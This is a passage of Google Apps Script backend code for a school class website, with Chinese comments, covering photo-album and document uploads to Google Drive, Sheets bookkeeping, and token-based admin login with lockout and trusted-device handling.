      if (albumsSheet) {
        const data = albumsSheet.getDataRange().getValues();
        const headers = data[0].map(h => String(h).trim());
        const idIdx = headers.indexOf('id');
        const countIdx = headers.indexOf('photoCount');
        const coverIdx = headers.indexOf('coverUrl');
        const updatedIdx = headers.indexOf('updatedAt');

        for (let r = 1; r < data.length; r++) {
          if (idIdx > -1 && String(data[r][idIdx]) === String(albumId)) {
            const oldCnt = parseInt(data[r][countIdx] || 0, 10);
            currentTotal = oldCnt + savedCount;
            const curCover = String(data[r][coverIdx] || '');

            if (countIdx > -1) albumsSheet.getRange(r + 1, countIdx + 1).setValue(currentTotal);
            if (coverIdx > -1 && (!curCover || curCover.trim() === '')) {
              albumsSheet.getRange(r + 1, coverIdx + 1).setValue(firstCoverUrl);
            }
            if (updatedIdx > -1) {
              albumsSheet.getRange(r + 1, updatedIdx + 1).setValue(new Date().toISOString());
            }
            break;
          }
        }
      }
    }

    // 若為最後一批，計算實際相片總數以確保 100% 精確，並清除快取
    if (isLastChunk) {
      try {
        const imageEntries = listAlbumImageEntries_(targetFolder);
        const preciseCount = imageEntries.length;
        let finalCover = firstCoverUrl;
        if (!finalCover && imageEntries.length > 0) {
          finalCover = 'https://drive.google.com/thumbnail?id=' + imageEntries[0].id + '&sz=w600';
        }
        currentTotal = preciseCount;
        const coverCandidateIds = sampleCoverCandidates_(imageEntries);

        if (ss) {
          const albumsSheet = ss.getSheetByName('Albums');
          if (albumsSheet) {
            const data = albumsSheet.getDataRange().getValues();
            const headers = data[0].map(h => String(h).trim());
            const idIdx = headers.indexOf('id');
            const countIdx = headers.indexOf('photoCount');
            const coverIdx = headers.indexOf('coverUrl');

            for (let r = 1; r < data.length; r++) {
              if (idIdx > -1 && String(data[r][idIdx]) === String(albumId)) {
                if (countIdx > -1) albumsSheet.getRange(r + 1, countIdx + 1).setValue(preciseCount);
                if (coverIdx > -1 && finalCover) albumsSheet.getRange(r + 1, coverIdx + 1).setValue(finalCover);
                break;
              }
            }
            // 封面候選失敗不得影響上傳結果（前端會退回固定封面）
            try { setAlbumCoverCandidates_(albumsSheet, albumId, coverCandidateIds); } catch (candErr) { console.warn('Cover candidates skipped: ' + candErr); }
          }
        }
      } catch (e) {
        console.warn('Precise count calculation skipped: ' + e);
      }
      clearAppDataCache_();
    }

    return {
      success: true,
      savedCount: savedCount,
      totalPhotos: currentTotal,
      isLastChunk: !!isLastChunk
    };
  } catch (err) {
    return {
      success: false,
      error: '上傳相片區塊失敗: ' + err.toString()
    };
  }
}

/**
 * 上傳多張照片至 Albums 資料夾並登記至 Albums 試算表
 * 支援 (category, title, filesArray, password) 或 postData 物件傳遞
 */
function uploadPhotosToAlbum(param1, param2, param3, param4, param5, param6) {
  let category, title, filesArray, password;

  if (typeof param1 === 'object' && param1 !== null && !Array.isArray(param1)) {
    category = param1.category;
    title = param1.title;
    filesArray = param1.files;
    password = param1.password || param2;
  } else if (param4 !== undefined && param5 === undefined) {
    // 4 個參數: (category, title, filesArray, password)
    category = param1;
    title = param2;
    filesArray = param3;
    password = param4;
  } else if (param6 !== undefined) {
    // 舊版 6 個參數相容: (year, month, category, title, filesArray, password)
    category = param3;
    title = param4;
    filesArray = param5;
    password = param6;
  } else {
    category = '班級主題';
    title = param2;
    filesArray = param3;
    password = param4;
  }

  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    category = String(category || '班級主題').trim();
    title = String(title || '').trim();

    if (!title || !filesArray || filesArray.length === 0) {
      return { success: false, error: '請提供活動主題及至少一張照片！' };
    }

    const folderName = title;
    const rootFolder = DriveApp.getFolderById(ALBUMS_FOLDER_ID);

    // 尋找是否已有同名子資料夾，若無則新建
    let targetFolder;
    const subFolders = rootFolder.getFoldersByName(folderName);
    if (subFolders.hasNext()) {
      targetFolder = subFolders.next();
    } else {
      targetFolder = rootFolder.createFolder(folderName);
      try {
        targetFolder.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      } catch (e) {
        console.warn('Set sharing error: ' + e);
      }
    }

    let uploadCount = 0;
    let firstCoverUrl = '';
    for (let i = 0; i < filesArray.length; i++) {
      const f = filesArray[i];
      const decodedBytes = Utilities.base64Decode(f.base64);
      const blob = Utilities.newBlob(decodedBytes, f.mimeType || 'image/jpeg', f.name || `photo_${i + 1}.jpg`);
      const newFile = targetFolder.createFile(blob);
      try {
        newFile.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      } catch (e) {}
      if (!firstCoverUrl) {
        firstCoverUrl = 'https://drive.google.com/thumbnail?id=' + newFile.getId() + '&sz=w600';
      }
      uploadCount++;
    }

    // 計算目前資料夾內總照片數
    let totalPhotos = 0;
    let finalCover = firstCoverUrl;
    const allFiles = targetFolder.getFiles();
    while (allFiles.hasNext()) {
      const file = allFiles.next();
      if (file.getMimeType().indexOf('image/') === 0) {
        totalPhotos++;
        if (!finalCover) {
          finalCover = 'https://drive.google.com/thumbnail?id=' + file.getId() + '&sz=w600';
        }
      }
    }

    // 同步登記至 Google Sheets Albums 表
    const ss = getSpreadsheet_();
    if (ss) {
      let albumsSheet = ss.getSheetByName('Albums');
      if (!albumsSheet) {
        albumsSheet = ss.insertSheet('Albums');
        albumsSheet.appendRow(['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt']);
        albumsSheet.getRange(1, 1, 1, 8).setFontWeight('bold').setBackground('#CCFBF1');
      }

      const data = albumsSheet.getDataRange().getValues();
      const headers = data[0].map(h => String(h).trim());
      const idIdx = headers.indexOf('id');
      const folderNameIdx = headers.indexOf('folderName');
      const folderId = targetFolder.getId();

      let targetRow = -1;
      for (let r = 1; r < data.length; r++) {
        if ((idIdx > -1 && String(data[r][idIdx]) === folderId) || 
            (folderNameIdx > -1 && String(data[r][folderNameIdx]) === folderName)) {
          targetRow = r + 1;
          break;
        }
      }

      const nowIso = new Date().toISOString();
      const rowData = {
        id: folderId,
        category: category,
        title: title,
        folderName: folderName,
        photoCount: totalPhotos,
        coverUrl: finalCover,
        folderUrl: targetFolder.getUrl(),
        updatedAt: nowIso
      };

      if (targetRow > -1) {
        headers.forEach((h, c) => {
          if (rowData[h] !== undefined) {
            albumsSheet.getRange(targetRow, c + 1).setValue(rowData[h]);
          }
        });
      } else {
        const newRow = headers.map(h => rowData[h] !== undefined ? rowData[h] : '');
        albumsSheet.appendRow(newRow);
      }
      try { setAlbumCoverCandidates_(albumsSheet, folderId, sampleCoverCandidates_(listAlbumImageEntries_(targetFolder))); } catch (candErr) { console.warn('Cover candidates skipped: ' + candErr); }
      clearAppDataCache_();
    }

    return {
      success: true,
      message: `成功上傳 ${uploadCount} 張照片至相簿「${folderName}」！`,
      folderId: targetFolder.getId(),
      folderName: folderName
    };
  } catch (err) {
    return {
      success: false,
      error: '上傳照片失敗: ' + err.toString()
    };
  }
}

/**
 * 儲存/編輯相簿資訊 (更新 Albums 試算表與 Drive 資料夾名稱)
 */
function saveAlbum(albumData, password) {
  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    if (!albumData || !albumData.id) {
      return { success: false, error: '缺少相簿編號！' };
    }

    const ss = getSpreadsheet_();
    let sheet = ss.getSheetByName('Albums');
    if (!sheet) {
      sheet = ss.insertSheet('Albums');
      sheet.appendRow(['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt']);
      sheet.getRange(1, 1, 1, 8).setFontWeight('bold').setBackground('#CCFBF1');
    }

    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(h => String(h).trim());
    const idIdx = headers.indexOf('id');

    let targetRow = -1;
    if (idIdx > -1) {
      for (let r = 1; r < data.length; r++) {
        if (String(data[r][idIdx]) === String(albumData.id)) {
          targetRow = r + 1;
          break;
        }
      }
    }

    const category = String(albumData.category || '班級主題').trim();
    const title = String(albumData.title || '').trim();
    const newFolderName = title;

    const updateFields = {
      id: albumData.id,
      category: category,
      title: title,
      folderName: newFolderName,
      updatedAt: new Date().toISOString()
    };

    if (targetRow > -1) {
      headers.forEach((h, c) => {
        if (updateFields[h] !== undefined) {
          sheet.getRange(targetRow, c + 1).setValue(updateFields[h]);
        }
      });
    } else {
      const newRow = headers.map(h => updateFields[h] !== undefined ? updateFields[h] : '');
      sheet.appendRow(newRow);
    }

    // 嘗試同步重命名 Google Drive 資料夾
    try {
      const driveFolder = DriveApp.getFolderById(albumData.id);
      if (driveFolder && newFolderName) {
        driveFolder.setName(newFolderName);
      }
    } catch (driveErr) {
      console.warn('Drive folder rename warning: ' + driveErr);
    }

    clearAppDataCache_();
    return {
      success: true,
      message: '相簿資訊已成功更新！'
    };
  } catch (err) {
    return {
      success: false,
      error: '儲存相簿失敗: ' + err.toString()
    };
  }
}

/**
 * 刪除相簿 (自 Albums 試算表刪除，並可選擇將 Drive 資料夾移入垃圾桶)
 */
function deleteAlbum(albumId, password) {
  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Albums');
    if (sheet) {
      const data = sheet.getDataRange().getValues();
      const idIdx = data[0].map(h => String(h).trim()).indexOf('id');
      if (idIdx > -1) {
        for (let r = 1; r < data.length; r++) {
          if (String(data[r][idIdx]) === String(albumId)) {
            sheet.deleteRow(r + 1);
            break;
          }
        }
      }
    }

    // 嘗試將 Drive 資料夾移至垃圾桶
    try {
      const driveFolder = DriveApp.getFolderById(albumId);
      if (driveFolder) {
        driveFolder.setTrashed(true);
      }
    } catch (e) {
      console.warn('Trash drive folder warning: ' + e);
    }

    clearAppDataCache_();
    return {
      success: true,
      message: '相簿已成功刪除！'
    };
  } catch (err) {
    return {
      success: false,
      error: '刪除相簿失敗: ' + err.toString()
    };
  }
}

// ---------- 常用文件：一份文件多個檔案（2026-10-19）----------
// Docs 工作表新增 files 欄：JSON 清單 [{name, ext, driveFileId, downloadUrl, size}]（最多 10 個）。
// 舊的單檔欄位（fileExtension、driveFileId、downloadUrl）仍保留，並同步成「第一個檔案」，舊版前端與其他讀取者照常能用；
// files 欄是空的就代表舊式單檔文件。檔案先用 uploadDocFile 一個一個傳到 Drive，最後由 saveDoc 一次登記整份清單。
const DOC_FILES_MAX = 10;
const DOC_FILE_MAX_BYTES = 25 * 1024 * 1024;
const DOC_FILE_EXTS = ['pdf', 'doc', 'docx', 'xls', 'xlsx', 'ppt', 'pptx', 'csv', 'txt', 'jpg', 'jpeg', 'png', 'zip', 'rar', '7z'];
const DOC_MIME_BY_EXT_ = {
  pdf: 'application/pdf', doc: 'application/msword', docx: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
  xls: 'application/vnd.ms-excel', xlsx: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
  ppt: 'application/vnd.ms-powerpoint', pptx: 'application/vnd.openxmlformats-officedocument.presentationml.presentation',
  csv: 'text/csv', txt: 'text/plain', jpg: 'image/jpeg', jpeg: 'image/jpeg', png: 'image/png',
  zip: 'application/zip', rar: 'application/vnd.rar', '7z': 'application/x-7z-compressed'
};

function docFileExtOf_(name) {
  const s = String(name == null ? '' : name);
  const i = s.lastIndexOf('.');
  return (i > -1 && i < s.length - 1) ? s.slice(i + 1).toLowerCase() : '';
}

// 檔名：控制字元（含換行）換成空白、斜線與反斜線換成底線、收斂空白；超過 200 字截短但保留副檔名
function cleanDocFileName_(name) {
  let s = String(name == null ? '' : name).replace(/[\u0000-\u001f\u007f]/g, ' ').replace(/[\/\\]/g, '_').replace(/\s+/g, ' ').trim();
  if (s.length > 200) {
    const ext = docFileExtOf_(s);
    const keep = ext && ext.length <= 10 ? '.' + ext : '';
    s = s.slice(0, 200 - keep.length) + keep;
  }
  return s;
}

// 單一檔案項目：只留認得的欄位並清理；沒有名稱或下載網址不是 http(s) 就回傳 null
function sanitizeDocFileEntry_(raw) {
  if (!raw || typeof raw !== 'object' || Array.isArray(raw)) return null;
  const name = cleanDocFileName_(raw.name);
  const url = typeof raw.downloadUrl === 'string' ? raw.downloadUrl.trim() : '';
  if (!name || !url || url.length > 2000 || !/^https?:\/\/\S+$/i.test(url)) return null;
  const extOk = function(x) { return /^(?=.*[a-z])[a-z0-9]{1,10}$/.test(x); };
  let ext = String(raw.ext == null ? '' : raw.ext).toLowerCase().replace(/^\.+/, '').trim();
  if (!extOk(ext)) {
    ext = docFileExtOf_(name);
    if (!extOk(ext)) ext = 'pdf';
  }
  const id = typeof raw.driveFileId === 'string' ? raw.driveFileId.trim() : '';
  const size = Math.floor(Number(raw.size));
  return {
    name: name,
    ext: ext,
    driveFileId: /^[A-Za-z0-9_-]{10,100}$/.test(id) ? id : '',
    downloadUrl: url,
    size: isFinite(size) && size > 0 ? size : 0
  };
}

// 儲存用：嚴格（有一筆不對就整份拒絕，不會悄悄丟掉）
function normalizeDocFiles_(raw) {
  if (!Array.isArray(raw)) return { error: '檔案清單格式不正確' };
  if (raw.length > DOC_FILES_MAX) return { error: '一份文件最多 ' + DOC_FILES_MAX + ' 個檔案（目前 ' + raw.length + ' 個）' };
  const out = [];
  for (let i = 0; i < raw.length; i++) {
    const f = sanitizeDocFileEntry_(raw[i]);
    if (!f) return { error: '第 ' + (i + 1) + ' 個檔案的名稱或下載網址不正確' };
    out.push(f);
  }
  return { files: out };
}

// 讀取用：寬鬆（儲存格損毀或有壞項目時略過，不能讓整個網站讀不到資料）
function parseDocFiles_(v) {
  let arr = v;
  if (typeof v === 'string') {
    const t = v.trim();
    if (!t) return [];
    try { arr = JSON.parse(t); } catch (e) { return []; }
  }
  if (!Array.isArray(arr)) return [];
  const out = [];
  for (let i = 0; i < arr.length && out.length < DOC_FILES_MAX; i++) {
    const f = sanitizeDocFileEntry_(arr[i]);
    if (f) out.push(f);
  }
  return out;
}

/**
 * 上傳「一個」檔案到 Docs 資料夾（不寫試算表）。伺服器端也檢查副檔名與 25 MB，不能只靠前端。
 * 回傳 file 清單項目，由前端收集後交給 saveDoc 一次登記。
 */
function uploadDocFile(fileObj, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!fileObj || typeof fileObj !== 'object' || typeof fileObj.base64 !== 'string' || !fileObj.base64 || typeof fileObj.name !== 'string' || !fileObj.name.trim()) {
      return { success: false, error: '缺少檔案內容或檔名' };
    }
    const name = cleanDocFileName_(fileObj.name);
    const ext = docFileExtOf_(name);
    if (DOC_FILE_EXTS.indexOf(ext) === -1) {
      return { success: false, error: '不支援這種檔案格式（可傳 PDF、Word、Excel、PowerPoint、文字、圖片、ZIP／RAR／7Z）' };
    }
    const tooBig = { success: false, error: '檔案太大，單檔最大 25 MB' };
    if (fileObj.base64.length > Math.ceil(DOC_FILE_MAX_BYTES / 3) * 4 + 4) return tooBig;   // 太大的不解碼
    const bytes = Utilities.base64Decode(fileObj.base64);
    if (bytes.length > DOC_FILE_MAX_BYTES) return tooBig;
    const mime = (typeof fileObj.mimeType === 'string' && fileObj.mimeType.trim()) ? fileObj.mimeType.trim() : (DOC_MIME_BY_EXT_[ext] || 'application/octet-stream');

    const folder = DriveApp.getFolderById(DOCS_FOLDER_ID);
    const newFile = folder.createFile(Utilities.newBlob(bytes, mime, name));
    let warning = '';
    try {
      newFile.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
    } catch (e) {
      warning = '檔案已上傳，但無法設成「知道連結的人可檢視」，家長可能下載不到，請到 Google Drive 手動分享。';
    }
    const fileId = newFile.getId();
    const result = {
      success: true,
      message: '檔案已上傳',
      file: { name: name, ext: ext, driveFileId: fileId, downloadUrl: 'https://drive.google.com/uc?export=download&id=' + fileId, size: bytes.length }
    };
    if (warning) result.warning = warning;
    return result;
  } catch (err) {
    return { success: false, error: '上傳文件失敗: ' + err.toString() };
  }
}

/**
 * 上傳文件至 Docs 資料夾並登記至 Docs 試算表
 */
function uploadDocument(docMeta, fileObj, password) {
  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    const rootFolder = DriveApp.getFolderById(DOCS_FOLDER_ID);
    const decodedBytes = Utilities.base64Decode(fileObj.base64);
    const blob = Utilities.newBlob(decodedBytes, fileObj.mimeType || 'application/pdf', fileObj.name);
    const newFile = rootFolder.createFile(blob);
    try {
      newFile.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
    } catch (e) {}

    const fileId = newFile.getId();
    const downloadUrl = 'https://drive.google.com/uc?export=download&id=' + fileId;
    const todayStr = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd');

    let ext = '';
    if (docMeta && docMeta.fileExtension) {
      ext = String(docMeta.fileExtension).toLowerCase().replace(/^\./, '').trim();
    } else if (fileObj && fileObj.name) {
      const m = String(fileObj.name).match(/\.([a-zA-Z0-9]+)$/);
      if (m) ext = m[1].toLowerCase();
    } else if (docMeta && docMeta.fileName) {
      const m = String(docMeta.fileName).match(/\.([a-zA-Z0-9]+)$/);
      if (m) ext = m[1].toLowerCase();
    }

    const docData = {
      id: docMeta.id || ('DOC-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss')),
      fileName: docMeta.fileName || fileObj.name,
      fileExtension: ext || 'pdf',
      category: docMeta.category || '一般文件',
      description: docMeta.description || '',
      driveFileId: fileId,
      downloadUrl: downloadUrl,
      updatedAt: todayStr
    };

    const saveResult = saveDoc(docData, password);
    if (!saveResult.success) {
      throw new Error(saveResult.error);
    }

    return {
      success: true,
      message: '文件已成功上傳並發佈！',
      fileId: fileId,
      downloadUrl: downloadUrl,
      docId: docData.id
    };
  } catch (err) {
    return {
      success: false,
      error: '上傳文件失敗: ' + err.toString()
    };
  }
}

/**
 * 上傳 Spotlight 圖片至 Google Drive Acticity 資料夾
 */
const SPOTLIGHT_IMAGE_MAX_BYTES = 10 * 1024 * 1024;
const SPOTLIGHT_IMAGE_MIME_ = { jpg: 'image/jpeg', jpeg: 'image/jpeg', png: 'image/png', webp: 'image/webp', gif: 'image/gif' };
function uploadSpotlightImage(fileObj, password) {
  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    const folder = getActivityFolder_();
    if (!folder) throw new Error('無法取得或建立 Google Drive Acticity 資料夾！');

    // 只收圖片、有大小上限（2026-10-23 紅隊檢查 L-4）：檔案類型依副檔名決定，不採用前端傳來的 mimeType
    if (!fileObj || typeof fileObj !== 'object' || typeof fileObj.base64 !== 'string' || !fileObj.base64) {
      return { success: false, error: '缺少圖片內容' };
    }
    const rawName = (typeof fileObj.name === 'string' && fileObj.name.trim()) ? fileObj.name : ('Spotlight_' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMdd_HHmmss') + '.jpg');
    const fileName = cleanDocFileName_(rawName);
    const mime = SPOTLIGHT_IMAGE_MIME_[docFileExtOf_(fileName)];
    if (!mime) return { success: false, error: '不支援這種檔案格式（只能上傳 JPG、PNG、WebP、GIF 圖片）' };
    const tooBig = { success: false, error: '圖片太大，單張最大 10 MB' };
    if (fileObj.base64.length > Math.ceil(SPOTLIGHT_IMAGE_MAX_BYTES / 3) * 4 + 4) return tooBig;   // 太大的不解碼
    const decodedBytes = Utilities.base64Decode(fileObj.base64);
    if (decodedBytes.length > SPOTLIGHT_IMAGE_MAX_BYTES) return tooBig;
    const blob = Utilities.newBlob(decodedBytes, mime, fileName);
    const newFile = folder.createFile(blob);
    try {
      newFile.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
    } catch (e) {
      console.warn('Set sharing failed: ' + e);
    }

    const fileId = newFile.getId();
    // 使用 Drive 高解析度縮圖網址 (sz=w1600)，可直接於 <img> 標籤無障礙顯示
    const imageUrl = 'https://drive.google.com/thumbnail?id=' + fileId + '&sz=w1600';

    return {
      success: true,
      fileId: fileId,
      fileName: fileName,
      imageUrl: imageUrl,
      folderUrl: folder.getUrl(),
      message: 'Spotlight 圖片已成功上傳至 Google Drive 的 Acticity 資料夾！'
    };
  } catch (err) {
    return {
      success: false,
      error: '上傳 Spotlight 圖片至 Acticity 資料夾失敗: ' + err.toString()
    };
  }
}

/**
 * 取得 Google Drive Acticity 資料夾內現有的所有圖片檔案（後台選圖用，需要登入 token；
 * 不提供匿名 GET，避免任何人列出資料夾內尚未公開的檔案）
 */
function getActivityImages(password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const folder = getActivityFolder_();
    if (!folder) return { success: false, error: '找不到或無法開啟 Acticity 資料夾', files: [] };

    const files = folder.getFiles();
    const list = [];
    while (files.hasNext()) {
      const f = files.next();
      const mime = f.getMimeType();
      if (mime.indexOf('image/') === 0) {
        list.push({
          id: f.getId(),
          name: f.getName(),
          imageUrl: 'https://drive.google.com/thumbnail?id=' + f.getId() + '&sz=w1600',
          viewUrl: f.getUrl(),
          updatedAt: Utilities.formatDate(f.getLastUpdated(), 'Asia/Taipei', 'yyyy-MM-dd HH:mm')
        });
      }
    }
    return { success: true, folderUrl: folder.getUrl(), files: list };
  } catch (err) {
    return { success: false, error: '讀取 Acticity 資料夾失敗: ' + err.toString(), files: [] };
  }
}

// -------------------------------------------------------------
// 管理員認證：密碼只在登入時比對一次，之後一律使用短效 token
// -------------------------------------------------------------

const AUTH_TOKEN_TTL_SEC = 7200;            // token 閒置 2 小時失效（每次使用會延長）
const AUTH_TOKEN_ABS_MAX_MS = 8 * 3600000;  // 不論是否活躍，最長 8 小時必須重新登入
const AUTH_MAX_FAILS = 5;                   // 連續輸錯幾次後鎖定
const AUTH_LOGIN_LOCK_WAIT_MS = 8000;       // 登入比對等待全域鎖的上限（需小於前端逾時）
const AUTH_LOCK_SEC = 900;                  // 鎖定時間（秒）= 15 分鐘
const AUTH_ERROR_MSG = '登入已逾時或無效，請重新登入。';
const AUTH_MIN_PASSWORD_LENGTH = 10;        // 後台變更密碼時的最短長度
// 受信任裝置（2026-10-23 紅隊檢查 M-2）：登入鎖定是全站共用的（GAS 取不到來源 IP），攻擊者每 15 分鐘故意輸錯 5 次，
// 老師就永遠登不進去。登入成功的裝置會拿到一把「裝置金鑰」（存在該瀏覽器的 localStorage，伺服器只存雜湊）；
// 鎖定期間，帶著有效裝置金鑰又輸入正確密碼的裝置仍可登入。沒有裝置金鑰的攻擊者照舊被鎖定。
const AUTH_DEVICE_TTL_MS = 90 * 86400000;   // 裝置金鑰 90 天不用就失效（每次登入延長）
const AUTH_DEVICE_MAX = 10;                 // 最多記住幾台裝置（超過就擠掉最舊的）
const AUTH_TRUSTED_MAX_FAILS = 20;          // 受信任裝置的累計錯誤上限（裝置金鑰外洩時，不能無限猜密碼）
const AUTH_DEVICES_KEY = 'TRUSTED_DEVICES';

/** 所有寫入端點驗證失敗時的統一回應；前端看到 authExpired 會自動回到登入畫面 */
function authFail_() {
  return { success: false, error: AUTH_ERROR_MSG, authExpired: true };
}

/** 比對試算表 Settings 內的管理員密碼（私有；只供登入與鎖定機制使用，絕不直接對外） */
function verifyAdminPassword_(password) {
  if (!password) return false;
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Settings');
    const settings = getSettingsObject_(sheet);
    const real = String(settings.ADMIN_PASSWORD || '').trim();
    // 試算表沒設密碼 → 一律拒絕（不退回任何內建預設密碼）
    if (!real) return false;
    const given = String(password).trim();
    // 逐字元比對、不提早結束，降低以回應時間猜測密碼的可能
    let diff = given.length ^ real.length;
    for (let i = 0; i < Math.max(given.length, real.length); i++) {
      diff |= (given.charCodeAt(i) || 0) ^ (real.charCodeAt(i) || 0);
    }
    return diff === 0;
  } catch (e) {
    // 讀取設定失敗時，寧可拒絕也不放行
    return false;
  }
}

function getAuthEpoch_() {
  return PropertiesService.getScriptProperties().getProperty('AUTH_EPOCH') || '0';
}

function issueToken_() {
  const token = (Utilities.getUuid() + Utilities.getUuid()).replace(/-/g, '');
  CacheService.getScriptCache().put('tok_' + token, getAuthEpoch_() + '|' + Date.now(), AUTH_TOKEN_TTL_SEC);
  return token;
}

/**
 * 驗證管理員 token（所有寫入端點都呼叫此函式，第二個參數沿用舊名 password，實際傳入的是 token）。
 * 只認 token：直接傳密碼進來一律回 false，所以即使被當成公開函式呼叫，也無法拿來猜密碼。
 */
function checkPassword(token) {
  if (!token || typeof token !== 'string' || token.length < 32 || token.length > 200) return false;
  try {
    const cache = CacheService.getScriptCache();
    const key = 'tok_' + token;
    const val = cache.get(key);
    if (!val) return false;
    const parts = String(val).split('|');
    if (parts[0] !== getAuthEpoch_()) return false;                       // 密碼已變更 → 舊 token 全部失效
    if (Date.now() - Number(parts[1] || 0) > AUTH_TOKEN_ABS_MAX_MS) {     // 超過絕對上限
      cache.remove(key);
      return false;
    }
    cache.put(key, val, AUTH_TOKEN_TTL_SEC);                              // 滑動延長閒置期限
    return true;
  } catch (e) {
    return false;
  }
}

/**
 * 登入：驗證管理員密碼並發給 token。
 * 連續輸錯 AUTH_MAX_FAILS 次後鎖定 AUTH_LOCK_SEC 秒，鎖定期間連正確密碼也不接受，且不再累計。
 */
function verifyPassword(password, deviceKey) {
  // 「讀失敗次數 → 比對密碼 → 寫回次數」要在鎖內完成（2026-10-23 紅隊檢查 L-1）：否則同時送出很多請求，
  // 每一個都在別人寫回之前讀到舊的次數，就能在被鎖定前多試很多次。鎖被佔住時回「稍後再試」，不比對、不計次。
  const lock = LockService.getScriptLock();
  if (!lock.tryLock(AUTH_LOGIN_LOCK_WAIT_MS)) {
    return { success: false, busy: true, error: '系統目前忙碌，請稍候幾秒再登入一次。' };
  }
  try {
    return verifyPasswordLocked_(password, deviceKey);
  } finally {
    try { lock.releaseLock(); } catch (releaseErr) {}
  }
}
function verifyPasswordLocked_(password, deviceKey) {
  const cache = CacheService.getScriptCache();
  const fails = Number(cache.get('login_fails') || 0);
  const trusted = isTrustedDevice_(deviceKey);
  // 沒有（有效）裝置金鑰：照原本規則，連續錯 5 次就鎖定；受信任裝置：累計錯誤超過上限才鎖定
  if (fails >= (trusted ? AUTH_TRUSTED_MAX_FAILS : AUTH_MAX_FAILS)) {
    return { success: false, locked: true, error: '嘗試次數過多，為保護帳號已暫時鎖定，請 15 分鐘後再試。' };
  }
  if (verifyAdminPassword_(password)) {
    // 鎖定中（有人在猜密碼）時，受信任裝置登入成功不能替別人解鎖：只有還沒鎖定時才歸零
    if (fails < AUTH_MAX_FAILS) cache.remove('login_fails');
    return { success: true, token: issueToken_(), expiresInSec: AUTH_TOKEN_TTL_SEC, message: '驗證成功', deviceKey: trustDevice_(deviceKey) };
  }
  const now = fails + 1;
  cache.put('login_fails', String(now), AUTH_LOCK_SEC);
  const limit = trusted ? AUTH_TRUSTED_MAX_FAILS : AUTH_MAX_FAILS;
  const left = limit - now;
  return {
    success: false,
    error: left > 0 ? ('密碼不正確' + (trusted ? '' : '（再錯 ' + left + ' 次將鎖定 15 分鐘）')) : '嘗試次數過多，為保護帳號已暫時鎖定，請 15 分鐘後再試。',
    locked: left <= 0
  };
}

/** 登出：讓 token 立即失效 */
function adminLogout(token) {
  try { if (token) CacheService.getScriptCache().remove('tok_' + token); } catch (e) {}
  return { success: true };
}

/** 檢查目前 token 是否仍有效（前端開頁時用來確認登入狀態） */
function adminCheckSession(token) {
  return checkPassword(token) ? { success: true } : authFail_();
}

function deviceKeyOk_(key) {
  return typeof key === 'string' && key.length >= 32 && key.length <= 200;
}
function deviceHash_(key) {
  return Utilities.base64Encode(Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, String(key)));
}
function loadDevices_() {
  let map = {};
  try {
    const parsed = JSON.parse(PropertiesService.getScriptProperties().getProperty(AUTH_DEVICES_KEY) || '{}');
    if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) map = parsed;
  } catch (e) {}
  const now = Date.now(), out = {};
  Object.keys(map).forEach(function(h) { if (Number(map[h]) > now) out[h] = Number(map[h]); });
  return out;
}
function saveDevices_(map) {
  PropertiesService.getScriptProperties().setProperty(AUTH_DEVICES_KEY, JSON.stringify(map));
}
function isTrustedDevice_(key) {
  if (!deviceKeyOk_(key)) return false;
  try { return Object.prototype.hasOwnProperty.call(loadDevices_(), deviceHash_(key)); } catch (e) { return false; }
}
/** 登入成功後：沿用（並延長）這台裝置的金鑰；沒有或已過期就發一把新的。回傳要交給瀏覽器保存的金鑰。 */
function trustDevice_(existingKey) {
  const map = loadDevices_();
  let key = existingKey;
  if (!deviceKeyOk_(key) || !Object.prototype.hasOwnProperty.call(map, deviceHash_(key))) {
    key = (Utilities.getUuid() + Utilities.getUuid()).replace(/-/g, '');
  }
  map[deviceHash_(key)] = Date.now() + AUTH_DEVICE_TTL_MS;
  const hashes = Object.keys(map).sort(function(a, b) { return map[a] - map[b]; });
  while (hashes.length > AUTH_DEVICE_MAX) delete map[hashes.shift()];
  saveDevices_(map);
  return key;
}
/** 密碼變更後呼叫：清除所有受信任裝置（被盜的裝置金鑰不能留到換密碼之後） */
function clearTrustedDevices_() {
  try { PropertiesService.getScriptProperties().deleteProperty(AUTH_DEVICES_KEY); } catch (e) {}
}

/** 密碼變更後呼叫：讓所有已發出的 token 立即失效 */
function bumpAuthEpoch_() {
  PropertiesService.getScriptProperties().setProperty('AUTH_EPOCH', String(Date.now()));
}

/** 試算表選單：解除登入鎖定（只能在試算表介面由擁有者按下） */
function menuResetLoginLock() {
  const ui = SpreadsheetApp.getUi();
  CacheService.getScriptCache().remove('login_fails');
  ui.alert('✅ 已解除登入鎖定。');
}

/**
 * 儲存/編輯 行事曆活動
 */
function saveEvent(eventData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Events');
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(h => String(h).trim());

    // 確保試算表具備 calendarPrompt 或 行事曆提示 欄位
    let promptColIndex = headers.indexOf('calendarPrompt');
